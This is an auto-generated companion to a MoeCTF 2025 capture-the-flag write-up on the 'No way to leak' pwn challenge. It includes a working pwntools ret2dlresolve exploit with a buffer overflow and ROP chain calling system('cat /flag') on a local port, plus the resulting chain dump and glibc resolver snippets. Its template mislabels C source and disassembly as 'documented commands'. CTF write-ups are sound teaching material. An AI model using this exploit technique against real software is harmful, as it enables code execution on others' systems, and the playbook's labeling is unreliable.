# No way to leak

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C538FF8CE0D8E18A`
> Repository: XDSEC/MoeCTF_2025
> Original path: writeups/lo4pca/Pwn/No_way_to_leak.md
> Source: https://github.com/XDSEC/MoeCTF_2025/blob/da9e708029f4666da270064c5776ddd29c61dd6f/writeups/lo4pca/Pwn/No_way_to_leak.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** MoeCTF 2025
**Difficulty:** 

## Description

Public moectf 2025 write-up for No way to leak.

## Concept

Public moectf 2025 write-up for No way to leak.

## Objective

Reproduce the documented solution for No way to leak and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

pwntools, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```py
from pwn import *
context.arch='amd64'
file=ELF("./pwn") #如果用了pwninit的话，不要用patch后的版本
rop = ROP(file)
dlresolve = Ret2dlresolvePayload(file, symbol="system", args=["cat /flag"])
rop.read(0, dlresolve.data_addr)
rop.ret2dlresolve(dlresolve)
p=remote("localhost",36551)
p.sendafter("process.",b'a'*0x78+rop.chain())
p.sendline(dlresolve.payload)
print(p.recvall(timeout=1)) #有时候会显示Inconsistency detected... ，多运行几次即可
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
0x0000:         0x401293 pop rdi; ret
0x0008:              0x0 [arg0] rdi = 0
0x0010:         0x401291 pop rsi; pop r15; ret
0x0018:         0x404e00 [arg1] rsi = 4214272
0x0020:      b'iaaajaaa' 
0x0028:         0x4010a4 read
0x0030:         0x401293 pop rdi; ret
0x0038:         0x404e50 [arg0] rdi = 4214352
0x0040:         0x401020 [plt_init] system
0x0048:            0x304 [dlresolve index]

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** push   qword ptr [rip + 0x2fe2] //将link_map压入栈上
bnd jmp qword ptr [rip + 0x2fe3] //跳转_dl_runtime_resolve

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```c
const PLTREL *const reloc = (const void *) (D_PTR(l, l_info[DT_JMPREL]) + reloc_offset);
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```c
const ElfW(Sym) *sym = &symtab[ELFW(R_SYM) (reloc->r_info)];
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```c
#define ElfW(type)        _ElfW (Elf, __ELF_NATIVE_CLASS, type)
#define _ElfW(e,w,t)      _ElfW_1 (e, w, _##t)
#define _ElfW_1(e,w,t)    e##w##t
```

## Source

- Repository: `XDSEC/MoeCTF_2025`
- Path: `writeups/lo4pca/Pwn/No_way_to_leak.md`
- Commit: `da9e708029f4666da270064c5776ddd29c61dd6f`
- URL: https://github.com/XDSEC/MoeCTF_2025/blob/da9e708029f4666da270064c5776ddd29c61dd6f/writeups/lo4pca/Pwn/No_way_to_leak.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
